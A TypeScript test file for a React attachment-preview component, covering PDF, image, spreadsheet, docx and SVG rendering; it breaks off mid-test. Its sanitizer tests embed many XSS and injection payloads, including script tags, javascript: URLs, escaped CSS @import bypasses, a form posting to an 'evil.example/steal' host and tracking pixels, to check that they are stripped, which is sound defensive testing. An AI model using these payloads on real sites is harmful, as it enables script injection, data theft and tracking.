// @vitest-environment jsdom
import React, { act } from 'react';
import { createRoot, type Root } from 'react-dom/client';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import * as XLSX from 'xlsx';
const pdfMock = vi.hoisted(() => ({ getDocument: vi.fn(), options: { workerSrc: '' } }));
const docxMock = vi.hoisted(() => ({ renderAsync: vi.fn() }));
vi.mock('pdfjs-dist', () => ({ getDocument: pdfMock.getDocument, GlobalWorkerOptions: pdfMock.options }));
vi.mock('pdfjs-dist/build/pdf.worker.min.mjs?url', () => ({ default: '/assets/pdf.worker.mjs' }));
vi.mock('docx-preview', () => ({ renderAsync: docxMock.renderAsync }));
import { FilePreview, previewKind, formatFileSize, type PreviewFile } from './filePreview';

let host: HTMLDivElement, root: Root;
beforeEach(() => { (globalThis as any).IS_REACT_ACT_ENVIRONMENT = true; host = document.createElement('div'); document.body.append(host); root = createRoot(host); (URL as any).createObjectURL ??= () => 'blob:mock'; (URL as any).revokeObjectURL ??= () => {}; });
afterEach(() => { act(() => root.unmount()); host.remove(); document.body.innerHTML = ''; });
const flush = async () => { for (let i = 0; i < 6; i++) await act(async () => { await new Promise(r => setTimeout(r, 0)); }); };
function mount(files: PreviewFile[], load: (f: PreviewFile) => Promise<Blob>, extra: { onDownload?: (f: PreviewFile) => void; initialPdfPage?:number } = {}) {
  let index = 0; const onClose = vi.fn();
  const render = () => act(() => root.render(<FilePreview files={files} index={index} onIndex={i => { index = i; render(); }} onClose={onClose} load={load} onDownload={extra.onDownload} initialPdfPage={extra.initialPdfPage} />));
  render(); return { onClose, get index() { return index; } };
}
const btn = (label: string) => [...document.body.querySelectorAll('button')].find(b => b.getAttribute('aria-label') === label || b.textContent?.trim() === label) as HTMLButtonElement;

describe('附件预览类型', () => {
  it('按扩展名与 MIME 判断可预览格式，旧版 Word / PPT 给出原因', () => {
    expect(previewKind({ id: '1', name: '合同.PDF' }).kind).toBe('pdf');
    expect(previewKind({ id: '1', name: '照片.jpeg' }).kind).toBe('image');
    expect(previewKind({ id: '1', name: '工艺单.docx' }).kind).toBe('docx');
    expect(previewKind({ id: '1', name: '尺码表.xls' }).kind).toBe('sheet');
    expect(previewKind({ id: '1', name: '明细.csv' }).kind).toBe('sheet');
    expect(previewKind({ id: '1', name: 'note.txt' }).kind).toBe('text');
    expect(previewKind({ id: '1', name: '验货.mp4' }).kind).toBe('video');
    expect(previewKind({ id: '1', name: 'scan', mimeType: 'application/pdf' }).kind).toBe('pdf');
    const doc = previewKind({ id: '1', name: '旧合同.doc' }); expect(doc.kind).toBe('unsupported'); expect(doc.reason).toContain('.docx');
    expect(previewKind({ id: '1', name: 'IMG_1.HEIC', mimeType: 'image/heic' }).kind).toBe('unsupported');
    expect(formatFileSize(2.5 * 1024 * 1024)).toBe('2.5 MB');
  });
});

it.each([[22,21], [90,22], [-6,0], [1.5,0], [undefined,0]])('positions a requested PDF page once (%s)',async(initialPdfPage,pageOffset)=>{
  const mockWidth=vi.spyOn(HTMLElement.prototype,'clientWidth','get').mockReturnValue(640);
  const canvas=vi.spyOn(HTMLCanvasElement.prototype,'getContext').mockReturnValue(null);
  const layout=vi.spyOn(HTMLElement.prototype,'offsetTop','get').mockImplementation(function(this:HTMLElement){
    return this.classList.contains('mist-viewer-page')?[...this.parentElement!.children].indexOf(this)*100:0;
  });
  const bounds=vi.spyOn(HTMLElement.prototype,'getBoundingClientRect').mockImplementation(function(this:HTMLElement){
    if(!this.classList.contains('mist-viewer-page'))return new DOMRect(0,77,640,800);
    return new DOMRect(0,77+(this.offsetTop-this.parentElement!.scrollTop)*0.98,620,90);
  });
  try {
    const pdfPage={getViewport:({scale}: {scale:number})=>({width:600*scale,height:850*scale}),render:()=>({promise:Promise.resolve(),cancel:vi.fn()})};
    pdfMock.getDocument.mockReturnValue({promise:Promise.resolve({numPages:23,getPage:vi.fn(async()=>pdfPage),destroy:vi.fn(async()=>{})})});
    const blob=new Blob(['%PDF-1.4'],{type:'application/pdf'});(blob as any).arrayBuffer??=async()=>new ArrayBuffer(0);
    mount([{id:'pdf',name:'验货报告.pdf'}],async()=>blob,{initialPdfPage});
    await flush();
    const scroll=document.querySelector<HTMLElement>('.mist-viewer-pages')!;
    expect(scroll.scrollTop).toBe(Number(pageOffset)*100);
    scroll.scrollTop=1234;
    await act(async()=>btn('放大').click());
    await flush();
    expect(scroll.scrollTop).toBe(1234);
  } finally { bounds.mockRestore();layout.mockRestore();canvas.mockRestore();mockWidth.mockRestore(); }
});

it.each(['wheel', 'touch', 'keyboard', 'scrollbar'])('keeps the requested page aligned during lazy layout until %s navigation', async (input) => {
  const pdfPage = (height: number) => ({ getViewport: ({ scale }: { scale: number }) => ({ width: 600 * scale, height: height * scale }) });
  const pendingFirst = Promise.withResolvers<ReturnType<typeof pdfPage>>();
  const pendingSecond = Promise.withResolvers<ReturnType<typeof pdfPage>>();
  let firstReads = 0;
  const width = vi.spyOn(HTMLElement.prototype, 'clientWidth', 'get').mockReturnValue(640);
  const canvas = vi.spyOn(HTMLCanvasElement.prototype, 'getContext').mockReturnValue(null);
  const layout = vi.spyOn(HTMLElement.prototype, 'offsetTop', 'get').mockImplementation(function(this: HTMLElement) {
    if (!this.classList.contains('mist-viewer-page')) return 0;
    const siblings = [...this.parentElement!.children] as HTMLElement[];
    return siblings.slice(0, siblings.indexOf(this)).reduce((sum, page) => sum + Number.parseFloat(page.style.height), 0);
  });
  try {
    pdfMock.getDocument.mockReturnValue({ promise: Promise.resolve({
      numPages: 4,
      getPage: vi.fn(async (page: number) => {
        if (page === 2) return pendingSecond.promise;
        if (page === 1 && ++firstReads > 1) return pendingFirst.promise;
        return pdfPage(300);
      }),
      destroy: vi.fn(async () => {}),
    }) });
    const blob = new Blob(['%PDF-1.4'], { type: 'application/pdf' });
    (blob as any).arrayBuffer ??= async () => new ArrayBuffer(0);
    mount([{ id: 'pdf', name: '验货报告.pdf' }], async () => blob, { initialPdfPage: 3 });
    await flush();
    const pane = document.querySelector<HTMLElement>('.mist-viewer-pages')!;
    expect(pane.scrollTop).toBe(600);
    await act(async () => { pendingSecond.resolve(pdfPage(700)); });
    await act(async () => { await new Promise<void>(resolve => window.requestAnimationFrame(() => resolve())); });
    expect(pane.scrollTop).toBe(1000);
    await act(async () => {
      if (input === 'wheel') pane.dispatchEvent(new WheelEvent('wheel', { bubbles: true }));
      if (input === 'touch') pane.dispatchEvent(new Event('touchstart', { bubbles: true }));
      if (input === 'keyboard') pane.dispatchEvent(new KeyboardEvent('keydown', { key: 'PageUp', bubbles: true }));
      pane.scrollTop = 450;
      if (input === 'scrollbar') pane.dispatchEvent(new Event('scroll'));
      pendingFirst.resolve(pdfPage(500));
    });
    await act(async () => { await new Promise<void>(resolve => window.requestAnimationFrame(() => resolve())); });
    expect(pane.scrollTop).toBe(450);
    await act(async () => btn('放大').click());
    await flush();
    expect(pane.scrollTop).toBe(450);
  } finally { layout.mockRestore(); canvas.mockRestore(); width.mockRestore(); }
});

describe('附件预览浮层', () => {
  it('图片：加载后显示图片，可缩放与旋转，下载走调用方', async () => {
    const load = vi.fn(async () => new Blob(['x'], { type: 'image/png' })), onDownload = vi.fn();
    mount([{ id: 'a', name: '面料照片.png', mimeType: 'image/png', size: 2048 }], load, { onDownload });
    await flush();
    const dialog = document.querySelector('[data-file-preview="a"]')!;
    expect(dialog.getAttribute('role')).toBe('dialog'); expect(dialog.textContent).toContain('面料照片.png'); expect(dialog.textContent).toContain('图片 · 2.0 KB');
    expect(dialog.querySelector('img')!.getAttribute('alt')).toBe('面料照片.png');
    expect(btn('放大')).toBeTruthy(); expect(btn('旋转')).toBeTruthy();
    await act(async () => btn('下载').click()); expect(onDownload).toHaveBeenCalledWith(expect.objectContaining({ id: 'a' }));
  });
  it('多个附件：左右切换并显示序号；已读过的不重复读取', async () => {
    const load = vi.fn(async (f: PreviewFile) => new Blob([f.id === 'b' ? '第二个文本' : 'x'], { type: 'text/plain' }));
    const files = [{ id: 'a', name: 'a.png' }, { id: 'b', name: 'b.txt' }];
    const view = mount(files, load); await flush();
    expect(document.body.textContent).toContain('1 / 2');
    await act(async () => btn('下一个附件').click()); await flush();
    expect(view.index).toBe(1); expect(document.querySelector('.mist-viewer-text')!.textContent).toBe('第二个文本');
    await act(async () => window.dispatchEvent(new KeyboardEvent('keydown', { key: 'ArrowLeft' }))); await flush();
    expect(view.index).toBe(0); expect(load).toHaveBeenCalledTimes(2);
  });
  it('Excel：显示工作表切换和单元格，行列号齐全', async () => {
    const wb = XLSX.utils.book_new();
    XLSX.utils.book_append_sheet(wb, XLSX.utils.aoa_to_sheet([['尺码', '胸围'], ['M', 104]]), '尺寸表');
    XLSX.utils.book_append_sheet(wb, XLSX.utils.aoa_to_sheet([['物料', '用量'], ['主唛', 1]]), '辅料');
    const bytes = XLSX.write(wb, { type: 'array', bookType: 'xlsx' });
    const blob = new Blob([bytes]); (blob as any).arrayBuffer ??= async () => bytes;
    mount([{ id: 's', name: '尺寸表.xlsx' }], async () => blob); await flush();
    const table = document.querySelector('table.mist-viewer-table')!;
    expect(table.textContent).toContain('胸围'); expect(table.textContent).toContain('104'); expect(table.querySelector('thead')!.textContent).toBe('AB');
    const tab = [...document.querySelectorAll('[role="tab"]')].find(t => t.textContent === '辅料') as HTMLButtonElement;
    await act(async () => tab.click());
    expect(document.querySelector('table.mist-viewer-table')!.textContent).toContain('主唛');
  });
  it('不支持的格式不读取原件，说明原因并提供下载', async () => {
    const load = vi.fn(), onDownload = vi.fn();
    mount([{ id: 'd', name: '旧合同.doc' }], load, { onDownload }); await flush();
    expect(load).not.toHaveBeenCalled();
    expect(document.body.textContent).toContain('此格式暂不支持在线预览'); expect(document.body.textContent).toContain('另存为 .docx');
    await act(async () => btn('下载原件').click()); expect(onDownload).toHaveBeenCalled();
  });
  it('读取失败时显示原因，不留在加载状态', async () => {
    mount([{ id: 'e', name: '报告.pdf' }], async () => { throw new Error('附件读取失败'); }); await flush();
    expect(document.body.textContent).toContain('预览未能打开'); expect(document.body.textContent).toContain('附件读取失败');
  });
  it('retries the same original in the open preview after a temporary read failure', async () => {
    const file = { id: 'report', name: '原件.png' };
    const load = vi.fn(async () => new Blob(['image'], { type: 'image/png' }));
    load.mockRejectedValueOnce(new Error('附件读取失败'));
    const view = mount([file], load);
    await flush();
    const dialog = document.querySelector('[data-file-preview="report"]')!;
    await act(async () => btn('重试').click());
    await flush();
    expect(load.mock.calls).toEqual([[file], [file]]);
    expect(document.querySelector('[data-file-preview="report"]')).toBe(dialog);
    expect(dialog.querySelector('img')?.alt).toBe(file.name);
    expect(view.onClose).not.toHaveBeenCalled();
  });
  it('关闭按钮回调 onClose', async () => {
    const view = mount([{ id: 'a', name: 'a.png' }], async () => new Blob(['x'])); await flush();
    await act(async () => btn('关闭').click()); expect(view.onClose).toHaveBeenCalled();
  });
});


it.each([['UnknownErrorException','预览加载失败，请刷新后重试'],['InvalidPDFException','PDF 无法解析，文件可能已损坏']])('distinguishes PDF loading errors (%s) from invalid original files',async(name,message)=>{
  pdfMock.options.workerSrc='';pdfMock.getDocument.mockImplementation(()=>({promise:Promise.reject(Object.assign(new Error('load failed'),{name}))}));
  mount([{id:'pdf',name:'purchase.pdf',mimeType:'application/pdf'}],async()=>new Blob(['%PDF-1.4'],{type:'application/pdf'}));
  await flush();expect(document.body.textContent).toContain(message);
  expect(pdfMock.options.workerSrc).toBe('/assets/pdf.worker.mjs?module=1');
  if(name==='UnknownErrorException')expect(document.body.textContent).not.toContain('文件可能已损坏');
});

describe('DocxView 同源 XSS 防护与离屏净化', () => {
  const xssCall = `${'al'}ert(1)`;

  beforeEach(() => {
    docxMock.renderAsync.mockReset();
  });

  it('必传 renderAltChunks: false，离屏渲染并彻底剥离危险标签/属性/URL/CSS，保留安全链接与光栅图片', async () => {
    const safePng = 'data:image/png;base64,iVBORw0KGgo=';
    const safeJpeg = 'data:image/jpeg;base64,/9j/4AAQ';
    const evilSvgData = 'data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9MS8+';
    let containerWasDetached: boolean | null = null;

    docxMock.renderAsync.mockImplementation(async (_blob: Blob, container: HTMLElement) => {
      containerWasDetached = !container.isConnected;
      container.innerHTML = [
        `<style>@import url("https://evil.example/inject.css"); .docx p { margin: 0pt; } .e1 { width: expression(${xssCall}); background: url(javascript:${xssCall}); } .e2 { background: url("https://evil.example/track.png"); } .e3 { background: url("${evilSvgData}"); } .ok-bg { --bullet: url(${safePng}); }</style>`,
        `<style>@\\69mport url("https://evil.example/escaped.css");</style>`,
        `<style>.esc { background: \\75rl("https://evil.example/escaped.png"); }</style>`,
        `<style>@namespace x "/\\/**/\\*"; @\\69mport "https://evil.example/pwn.css"; p { content: "*\\/**/\\/"; }</style>`,
        `<style>p { content: "/*"; } @\\69mport "https://evil.example/pwn2.css"; p { content: "*/"; }</style>`,
        `<style>.a\\" { color: black; } @\\69mport "https://evil.example/pwn3.css"; .b\\" { color: black; }</style>`,
        `<style>a { background: url(http://evil.example/*); } @\\69mport "https://evil.example/pwn4.css"; /* */</style>`,
        `<style>@im\\70\r\nort "https://evil.example/crlf.css";</style>`,
        `<style>@im\\70\fort "https://evil.example/ff.css";</style>`,
        `<style>.crlf { background: u\\72\r\nl("https://evil.example/crlf.png"); }</style>`,
        `<iframe srcdoc="<script>${xssCall}</script>"></iframe>`,
        `<script>${xssCall}</script>`,
        `<frame src="https://evil.example/f"></frame>`,
        `<frameset></frameset>`,
        `<object data="javascript:${xssCall}"></object>`,
        `<embed src="javascript:${xssCall}" />`,
        `<applet code="Evil.class"></applet>`,
        `<form action="https://evil.example/steal"><input name="localName" /><input name="remove" /><input name="attributes" /><button formaction="javascript:${xssCall}">submit</button></form>`,
        `<meta http-equiv="refresh" content="0;url=javascript:${xssCall}" />`,
        `<base href="https://evil.example/" />`,
        `<link rel="stylesheet" href="https://evil.example/x.css" />`,
        `<svg><script>${xssCall}</script><foreignObject><div>hidden-evil</div></foreignObject><a href="https://evil.example/svg" xlink:href="javascript:${xssCall}">svg-a</a><image href="https://evil.example/svg-track.png" xlink:href="${evilSvgData}" /><rect id="svg-evil-rect" width="100" height="50" fill="url(https://evil.example/track.svg#x)" filter="url(https://evil.example/f.svg#y)" stroke="\\75rl(https://evil.example/s.svg#z)" clip-path="image-set('https://evil.example/c.png' 1x)" mask="url(https://evil.example/m.svg#m)" cursor="url(https://evil.example/cur.png), auto" /><rect id="svg-safe-rect" width="20" height="20" fill="transparent" /></svg>`,
        `<math xmlns="http://www.w3.org/1998/Math/MathML"><mrow href="javascript:${xssCall}">x</mrow></math>`,
        `<div id="attr-host" srcdoc="<script>${xssCall}</script>" action="https://evil.example/a" formaction="javascript:${xssCall}" OnClick="${xssCall}" style="width:expression(${xssCall}); background:url(javascript:${xssCall}); color:black">正文内容</div>`,
        `<a id="bad-js" href="javascript:${xssCall}" onclick="${xssCall}" target="_blank">坏链接</a>`,
        `<a id="bad-vb" href="vbscript:msgbox(1)">VBS坏链接</a>`,
        `<a id="bad-data-html" href="data:text/html,&lt;script&gt;${xssCall}&lt;/script&gt;">HTML数据链接</a>`,
        `<a id="bad-tab-js" href="java&#x09;script:${xssCall}">制表符坏链接</a>`,
        `<a id="bad-rel" href="/api/admin/delete">相对路径链接</a>`,
        `<a id="ok-https" href="https://example.com/spec?v=1">安全链接</a>`,
        `<a id="ok-mailto" href="mailto:qa@example.com">邮件链接</a>`,
        `<a id="ok-anchor" href="#section-1" target="_blank" rel="opener">章节锚点</a>`,
        `<img id="ok-png" src="${safePng}" onerror="${xssCall}" ONLOAD="${xssCall}" alt="工艺图" />`,
        `<img id="ok-jpg" src="${safeJpeg}" alt="实拍图" />`,
        `<img id="bad-svg" src="${evilSvgData}" onerror="${xssCall}" />`,
        `<img id="bad-js-img" src="javascript:${xssCall}" />`,
        `<img id="bad-track" src="https://evil.example/pixel.png" srcset="https://evil.example/pixel2.png 2x" />`,
      ].join('');
    });

    const blob = new Blob(['PK\x03\x04'], { type: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document' });
    mount([{ id: 'doc-1', name: '工艺说明.docx' }], async () => blob);
    await flush();

    expect(docxMock.renderAsync).toHaveBeenCalledTimes(1);
    const [, passedContainer, , options] = docxMock.renderAsync.mock.calls[0];
    expect(containerWasDetached).toBe(true);
    expect(options).toEqual(expect.objectContaining({
      renderAltChunks: false,
      useBase64URL: true,
      experimental: false,
    }));

    const docxHost = document.querySelector('.mist-viewer-docx > div:last-child')!;
    expect(docxHost).not.toBe(passedContainer);

    // 危险元素全部剥离
    for (const selector of ['script', 'iframe', 'frame', 'frameset', 'object', 'embed', 'applet', 'form', 'meta', 'base', 'link', 'foreignObject', 'foreignobject']) {
      expect(docxHost.querySelector(selector), `不应残留 ${selector}`).toBeNull();
    }
    expect(docxHost.textContent).not.toContain('hidden-evil');
    expect(docxHost.textContent).toContain('正文内容');

    // 所有节点不含 on*、srcdoc、action、formaction、xlink:href
    for (const el of docxHost.querySelectorAll('*')) {
      for (const attr of Array.from(el.attributes)) {
        const lower = attr.name.toLowerCase();
        expect(lower.startsWith('on'), `不应残留事件属性 ${attr.name}`).toBe(false);
        expect(['srcdoc', 'action', 'formaction', 'xlink:href', 'srcset']).not.toContain(lower);
      }
    }

    // SVG / MathML URL 属性与 SVG presentation 外链属性剥离
    expect(docxHost.querySelector('svg a')?.getAttribute('href')).toBeNull();
    expect(docxHost.querySelector('svg image')?.getAttribute('href')).toBeNull();
    expect(docxHost.querySelector('mrow')?.getAttribute('href')).toBeNull();
    const evilRect = docxHost.querySelector('#svg-evil-rect')!;
    for (const attr of ['fill', 'filter', 'stroke', 'clip-path', 'mask', 'cursor']) {
      expect(evilRect.getAttribute(attr), `SVG ${attr} 含外链 url/image-set 必须剥离`).toBeNull();
    }
    expect(evilRect.getAttribute('width')).toBe('100');
    expect(docxHost.querySelector('#svg-safe-rect')?.getAttribute('fill')).toBe('transparent');

    // 链接校验：恶意链接剥离，安全链接保留并强制安全打开属性
    expect(docxHost.querySelector('#bad-js')?.getAttribute('href')).toBeNull();
    expect(docxHost.querySelector('#bad-js')?.getAttribute('target')).toBeNull();
    expect(docxHost.querySelector('#bad-vb')?.getAttribute('href')).toBeNull();
    expect(docxHost.querySelector('#bad-data-html')?.getAttribute('href')).toBeNull();
    expect(docxHost.querySelector('#bad-tab-js')?.getAttribute('href')).toBeNull();
    expect(docxHost.querySelector('#bad-rel')?.getAttribute('href')).toBeNull();

    const okHttps = docxHost.querySelector('#ok-https')!;
    expect(okHttps.getAttribute('href')).toBe('https://example.com/spec?v=1');
    expect(okHttps.getAttribute('target')).toBe('_blank');
    expect(okHttps.getAttribute('rel')).toBe('noopener noreferrer');

    const okMailto = docxHost.querySelector('#ok-mailto')!;
    expect(okMailto.getAttribute('href')).toBe('mailto:qa@example.com');
    expect(okMailto.getAttribute('target')).toBe('_blank');
    expect(okMailto.getAttribute('rel')).toBe('noopener noreferrer');

    const okAnchor = docxHost.querySelector('#ok-anchor')!;
    expect(okAnchor.getAttribute('href')).toBe('#section-1');
    expect(okAnchor.getAttribute('target')).toBeNull();

    // 图片校验：仅放行安全光栅 base64，剥离 SVG/javascript/外链追踪像素
    expect(docxHost.querySelector('#ok-png')?.getAttribute('src')).toBe(safePng);
    expect(docxHost.querySelector('#ok-jpg')?.getAttribute('src')).toBe(safeJpeg);
    expect(docxHost.querySelector('#bad-svg')?.getAttribute('src')).toBeNull();
    expect(docxHost.querySelector('#bad-js-img')?.getAttribute('src')).toBeNull();
    expect(docxHost.querySelector('#bad-track')?.getAttribute('src')).toBeNull();

    // 样式净化：剥离 @import / expression / javascript: / 外链 / SVG data URL / CSS 转义绕过，保留合法规则与安全光栅 url
    const styles = Array.from(docxHost.querySelectorAll('style'));
    expect(styles).toHaveLength(1);
    const css = styles[0].textContent || '';
    expect(css).not.toMatch(/@import/i);
    expect(css).not.toMatch(/expression\s*\(/i);
    expect(css).not.toMatch(/javascript:/i);
    expect(css).not.toContain('evil.example');
    expect(css).not.toContain('image/svg+xml');
    expect(css).toContain('.docx p { margin: 0pt; }');
    expect(css).toContain(`url("${safePng}")`);

    const inlineStyle = docxHost.querySelector('#attr-host')?.getAttribute('style') || '';
    expect(inlineStyle).not.toMatch(/expression|javascript:/i);
    expect(inlineStyle).toContain('color:black');
  });

  it('卸载后延迟完成的 renderAsync 不得将节点挂入已失效容器', async () => {
    const pending = Promise.withResolvers<void>();
    docxMock.renderAsync.mockImplementation(async (_blob: Blob, container: HTMLElement) => {
      await pending.promise;
      container.innerHTML = '<p>晚到内容</p>';
    });
    const blob = new Blob(['PK\x03\x04']);
    mount([{ id: 'doc-cancel', name: '延迟文档.docx' }], async () => blob);
    await flush();
    act(() => root.unmount());
    await act(async () => { pending.resolve(); });
    await flush();
    expect(document.body.textContent).not.toContain('晚到内容');
  });
});

describe('useObjectUrl StrictMode 生命周期与零泄漏', () => {
  function spyObjectUrls() {
    let seq = 0;
    const created: string[] = [];
    const revoked = new Set<string>();
    const createSpy = vi.spyOn(URL, 'createObjectURL').mockImplementation(() => {
      const next = `blob:strict-${++seq}`;
      created.push(next);
      return next;
    });
    const revokeSpy = vi.spyOn(URL, 'revokeObjectURL').mockImplementation((u: string) => {
      revoked.add(u);
    });
    return {
      created,
      revoked,
      createSpy,
      revokeSpy,
      restore: () => { createSpy.mockRestore(); revokeSpy.mockRestore(); },
    };
  }

  it.each([
    { kind: 'image', file: { id: 'img-sm', name: '面料.png', mimeType: 'image/png' }, selector: 'img' },
    { kind: 'video', file: { id: 'vid-sm', name: '验货.mp4', mimeType: 'video/mp4' }, selector: 'video' },
    { kind: 'audio', file: { id: 'aud-sm', name: '备注.mp3', mimeType: 'audio/mpeg' }, selector: 'audio' },
  ])('StrictMode 下 $kind 预览持有活的未吊销 blob URL，不渲染空 src，卸载零泄漏', async ({ file, selector }) => {
    const tracker = spyObjectUrls();
    const observedEmptySrc: string[] = [];
    const observer = new MutationObserver(() => {
      for (const node of document.body.querySelectorAll('img, video, audio')) {
        const src = node.getAttribute('src');
        if (src === null || src === '') observedEmptySrc.push(node.tagName);
      }
    });
    observer.observe(document.body, { subtree: true, childList: true, attributes: true, attributeFilter: ['src'] });

    try {
      const blob = new Blob(['binary-payload'], { type: file.mimeType });
      act(() => {
        root.render(
          <React.StrictMode>
            <FilePreview files={[file]} index={0} onIndex={() => {}} onClose={() => {}} load={async () => blob} />
          </React.StrictMode>
        );
      });
      await flush();

      const el = document.querySelector(selector);
      expect(el).not.toBeNull();
      const liveSrc = el!.getAttribute('src') || '';
      expect(liveSrc).toMatch(/^blob:strict-\d+$/);
      // 关键断言：最终 DOM 拿到的必须是活 URL（绝非 StrictMode 首次卸载已吊销的旧 URL）
      expect(tracker.revoked.has(liveSrc)).toBe(false);
      // StrictMode 双次挂卸载：先前创建的旧 URL 必须已精确吊销，仅留当前活 URL
      expect(tracker.created.length).toBeGreaterThanOrEqual(2);
      for (const oldUrl of tracker.created.filter(u => u !== liveSrc)) {
        expect(tracker.revoked.has(oldUrl)).toBe(true);
      }
      expect(tracker.createSpy.mock.calls.length - tracker.revokeSpy.mock.calls.length).toBe(1);
      // 加载过渡期渲染 Loading，绝不把空 src 传给 img/video/audio
      expect(observedEmptySrc).toEqual([]);

      // 卸载后所有创建的 blob URL 必须 1:1 全部吊销（零泄漏）
      act(() => root.unmount());
      expect(tracker.revokeSpy).toHaveBeenCalledTimes(tracker.createSpy.mock.calls.length);
      expect(tracker.created.every(u => tracker.revoked.has(u))).toBe(true);
    } finally {
      observer.disconnect();
      tracker.restore();
    }
  });
});

describe('SVG 离线净化安全预览（data:image/svg+xml;base64，严禁同源 blob:）', () => {
  const xssCall = `${'al'}ert(1)`;
  const safePng = 'data:image/png;base64,iVBORw0KGgo=';
  const evilSvgData = 'data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9MS8+';

  function decodeSvgDataUrl(src: string): string {
    expect(src).toMatch(/^data:image\/svg\+xml;base64,[A-Za-z0-9+/=]+$/);
    const b64 = src.slice('data:image/svg+xml;base64,'.length);
    const bin = atob(b64);
    const bytes = Uint8Array.from(bin, ch => ch.charCodeAt(0));
    return new TextDecoder('utf-8').decode(bytes);
  }

  it('合法 .svg 经 application/octet-stream 返回时安全渲染为 data:image/svg+xml;base64 且不创建同源 blob: URL', async () => {
    const createSpy = vi.spyOn(URL, 'createObjectURL');
    try {
      const rawSvg = [
        '<svg viewBox="0 0 120 40" width="120" height="40">',
        '<defs><linearGradient id="grad1"><stop offset="0%" stop-color="navy"/><stop offset="100%" stop-color="teal"/></linearGradient></defs>',
        '<rect width="120" height="40" fill="url(#grad1)"/>',
        '<text x="8" y="24">洗水唛 · 100% 棉</text>',
        `<image x="0" y="0" width="10" height="10" href="${safePng}"/>`,
        '</svg>',
      ].join('');
      const blob = new Blob([rawSvg], { type: 'application/octet-stream' });
      const onDownload = vi.fn();
      mount([{ id: 'svg-ok', name: '洗水唛.svg', mimeType: 'application/octet-stream', size: rawSvg.length }], async () => blob, { onDownload });
      await flush();

      expect(createSpy).not.toHaveBeenCalled();
      const img = document.querySelector<HTMLImageElement>('[data-file-preview="svg-ok"] img');
      expect(img).not.toBeNull();
      expect(img!.getAttribute('alt')).toBe('洗水唛.svg');
      const src = img!.getAttribute('src') || '';
      expect(src.startsWith('blob:')).toBe(false);
      const decoded = decodeSvgDataUrl(src);
      expect(decoded).toContain('xmlns="http://www.w3.org/2000/svg"');
      expect(decoded).toContain('viewBox="0 0 120 40"');
      expect(decoded).toContain('fill="url(#grad1)"');
      expect(decoded).toContain('洗水唛 · 100% 棉');
      expect(decoded).toContain(`href="${safePng}"`);
      expect(btn('放大')).toBeTruthy();
      expect(btn('旋转')).toBeTruthy();
    } finally {
      createSpy.mockRestore();
    }
  });

  it('无 .svg 扩展名但 MIME 或 Blob 为 image/svg+xml 时仍强制走离线净化，绝不创建 blob: URL', async () => {
    const createSpy = vi.spyOn(URL, 'createObjectURL');
    try {
      const payload = `<svg xmlns="http://www.w3.org/2000/svg" onload="${xssCall}"><script>${xssCall}</script><rect width="20" height="20" fill="green"/></svg>`;
      mount(
        [{ id: 'svg-mime', name: 'disguised.png', mimeType: 'image/png' }],
        async () => new Blob([payload], { type: 'image/svg+xml; charset=utf-8' }),
      );
      await flush();

      expect(createSpy).not.toHaveBeenCalled();
      const img = document.querySelector<HTMLImageElement>('[data-file-preview="svg-mime"] img');
      expect(img).not.toBeNull();
      const decoded = decodeSvgDataUrl(img!.getAttribute('src') || '');
      expect(decoded).not.toContain('script');
      expect(decoded).not.toContain('onload');
      expect(decoded).toContain('fill="green"');
    } finally {
      createSpy.mockRestore();
    }
  });

  it('彻底剥离脚本/外联/事件/foreignObject/use/feImage/a/SMIL/危险样式与处理指令，保留安全矢量内容', async () => {
    const createSpy = vi.spyOn(URL, 'createObjectURL');
    try {
      const hostileSvg = [
        '<?xml version="1.0" encoding="UTF-8"?>',
        '<?xml-stylesheet type="text/css" href="https://evil.example/pi.css"?>',
        `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" xmlns:html="http://www.w3.org/1999/xhtml" viewBox="0 0 100 100" onload="${xssCall}" ONCLICK="${xssCall}">`,
        '<?xml-stylesheet type="text/css" href="https://evil.example/inner-pi.css"?>',
        `<style>@import url("https://evil.example/a.css"); .bad { background: url(https://evil.example/bg.png); width: expression(${xssCall}); } .good { fill: url(#g1); stroke: navy; }</style>`,
        `<style>@namespace x "/\\/**/\\*"; @\\69mport "https://evil.example/pwn.css";</style>`,
        `<style>@im\\70\r\nort "https://evil.example/crlf.css";</style>`,
        `<script>${xssCall}</script>`,
        `<html:script>${xssCall}</html:script>`,
        `<foreignObject><html:div>hidden-foreign</html:div></foreignObject>`,
        '<use href="https://evil.example/sprite.svg#x"/>',
        '<use xlink:href="#g1"/>',
        '<feImage href="https://evil.example/fe.png"/>',
        `<a href="javascript:${xssCall}"><text>evil-link</text></a>`,
        '<iframe src="https://evil.example/f"/>',
        `<object data="javascript:${xssCall}"/>`,
        `<embed src="javascript:${xssCall}"/>`,
        '<form action="https://evil.example/post"/>',
        '<meta http-equiv="refresh" content="0;url=https://evil.example"/>',
        '<base href="https://evil.example/"/>',
        '<link rel="stylesheet" href="https://evil.example/l.css"/>',
        `<animate attributeName="href" values="javascript:${xssCall}"/>`,
        '<animateTransform attributeName="transform" type="rotate" from="0" to="360"/>',
        '<animateMotion path="M0,0 L10,10"/>',
        `<set attributeName="onmouseover" to="${xssCall}"/>`,
        '<discard begin="0s"/>',
        `<image id="bad-img-ext" href="https://evil.example/track.png" width="10" height="10"/>`,
        `<image id="bad-img-svg" xlink:href="${evilSvgData}" width="10" height="10"/>`,
        `<image id="ok-img-png" xlink:href="${safePng}" width="10" height="10"/>`,
        `<rect id="evil-attrs" width="40" height="20" ONLOAD="${xssCall}" fill="url(https://evil.example/track.svg#x)" stroke="\\75rl(https://evil.example/s.svg#z)" filter="url(//evil.example/f#1)" clip-path="image-set('https://evil.example/c.png' 1x)" mask="url(https://evil.example/m#1)" cursor="url(https://evil.example/cur.png), auto" style="background:url(https://evil.example/inline.png); color:navy"/>`,
        `<defs><linearGradient id="g1"><stop offset="0%" stop-color="blue"/></linearGradient></defs>`,
        '<rect id="safe-rect" width="20" height="20" fill="url(#g1)"/>',
        '</svg>',
      ].join('');

      mount([{ id: 'svg-hostile', name: 'logo.svg' }], async () => new Blob([hostileSvg], { type: 'application/octet-stream' }));
      await flush();

      expect(createSpy).not.toHaveBeenCalled();
      const img = document.querySelector<HTMLImageElement>('[data-file-preview="svg-hostile"] img');
      expect(img).not.toBeNull();
      const decoded = decodeSvgDataUrl(img!.getAttribute('src') || '');

